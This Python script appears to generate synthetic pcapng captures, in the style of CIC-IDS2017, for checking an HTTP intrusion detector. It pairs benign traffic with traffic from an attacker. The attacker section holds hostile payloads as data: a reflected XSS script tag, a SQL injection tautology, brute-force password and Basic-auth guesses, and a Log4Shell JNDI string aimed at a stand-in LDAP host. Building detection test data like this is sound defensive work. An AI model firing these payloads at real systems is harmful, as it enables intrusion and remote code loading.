#!/usr/bin/env python3
# SPDX-License-Identifier: LicenseRef-HookProbe-HRL-1.0
"""Doc 96 section 9: SYNTHETIC day pcaps (pcapng, like CIC's) for the mechanics check only. Never the real data.

Each day file has a benign office client, which v3 flags and v4 must not, and an attacker at 172.16.0.1, which v4
must catch:
  benign: a cookie `...; IDE=abc; id=5`, a User-Agent with `; sh `, a /cgi-bin/ GET with `;` in Accept,
          an IPP POST whose binary body has `../`, Digest auth that changes on every request, 3 logins with distinct
          passwords (below H6)
  attack: an XSS GET; a form POST whose body is a SQLi tautology (v3 cannot see bodies); 12 GET logins with distinct
          passwords (H6); 12 Basic-auth guesses (H6); `${jndi:` in a User-Agent (header-scoped jndi)
Usage: http96_synth.py <out dir>   -> Tuesday-WorkingHours.pcap, Wednesday-workingHours.pcap, Friday-WorkingHours.pcap
"""
import base64, struct, sys

A, V, C, W = [172, 16, 0, 1], [192, 168, 10, 50], [192, 168, 10, 9], [192, 168, 10, 3]


def ip(s, d, l4): return struct.pack(">BBHHHBBH4s4s", 0x45, 0, 20 + len(l4), 0, 0, 64, 6, 0, bytes(s), bytes(d)) + l4
def tcp(sp, dp, pl): return struct.pack(">HHIIBBHHH", sp, dp, 1, 1, 0x50, 0x18, 1024, 0, 0) + pl
def eth(p): return b"\x02" * 6 + b"\x04" * 6 + b"\x08\x00" + p


def http(s, d, sp, method, target, headers=b"", body=b""):
    pl = method + b" " + target + b" HTTP/1.1\r\nHost: x\r\n" + headers + b"\r\n" + body
    return eth(ip(s, d, tcp(sp, 80, pl)))


def rsp(s, d, sp, code=b"200"): return eth(ip(d, s, tcp(80, sp, b"HTTP/1.1 " + code + b" OK\r\n\r\n")))


def pcapng(path, frames):
    def blk(t, body):
        body += b"\0" * (-len(body) % 4)
        n = 12 + len(body)
        return struct.pack("<II", t, n) + body + struct.pack("<I", n)
    with open(path, "wb") as o:
        o.write(blk(0x0A0D0D0A, struct.pack("<IHHq", 0x1A2B3C4D, 1, 0, -1)))
        o.write(blk(1, struct.pack("<HHI", 1, 0, 262144)))
        for ts, f in sorted(frames, key=lambda x: x[0]):
            us = int(round(ts * 1e6))
            o.write(blk(6, struct.pack("<IIIII", 0, us >> 32, us & 0xFFFFFFFF, len(f), len(f)) + f))


def day(t0):
    fr, sp = [], [50000]
    def add(t, s, d, *a, **k):
        sp[0] += 1
        fr.extend([(t, http(s, d, sp[0], *a, **k)), (t + .01, rsp(s, d, sp[0]))])
    ua = b"User-Agent: Mozilla/5.0 (X11; sh x86_64)\r\n"
    for i in range(40):                                                    # benign client, every 30 s
        t = t0 + 13 * 3600 + i * 30
        add(t, C, W, b"GET", b"/news/%d" % (i % 9), ua + b"Cookie: a=1; IDE=abc; id=5\r\n")
    add(t0 + 13 * 3600 + 5, C, W, b"GET", b"/cgi-bin/status", b"Accept: text/html;q=0.9\r\n")
    add(t0 + 13 * 3600 + 7, C, W, b"POST", b"/ipp/print", b"Content-Type: application/ipp\r\n", b"\x01\x01../../x")
    for i in range(12):
        add(t0 + 13 * 3600 + 60 + i, C, W, b"GET", b"/cam/feed",
            b'Authorization: Digest username="u", nonce="%d", response="%032x"\r\n' % (i, i))
    for i in range(3):
        add(t0 + 13 * 3600 + 90 + i, C, W, b"POST", b"/login",
            b"Content-Type: application/x-www-form-urlencoded\r\n", b"user=me&password=typo%d" % i)
    t = t0 + 15 * 3600                                                     # attacker
    add(t, A, V, b"GET", b"/dvwa/xss_r/?name=%3Cscript%3Ealert(1)%3C/script%3E")
    add(t + 1, A, V, b"POST", b"/dvwa/sqli/", b"Content-Type: application/x-www-form-urlencoded\r\n",
        b"id=1' or '1'='1&Submit=Submit")
    for i in range(12):
        add(t + 10 + i, A, V, b"GET", b"/dvwa/brute/?username=admin&password=guess%d&Login=Login" % i)
        add(t + 30 + i, A, V, b"GET", b"/admin/",
            b"Authorization: Basic " + base64.b64encode(b"admin:pw%d" % i) + b"\r\n")
    add(t + 60, A, V, b"GET", b"/", b"User-Agent: ${jndi:ldap://x.example/a}\r\n")
    return fr


base = 1499040000                                                          # 2017-07-03 00:00 UTC
for name, d in (("Tuesday-WorkingHours.pcap", 1), ("Wednesday-workingHours.pcap", 2), ("Friday-WorkingHours.pcap", 4)):
    pcapng(sys.argv[1] + "/" + name, day(base + d * 86400))
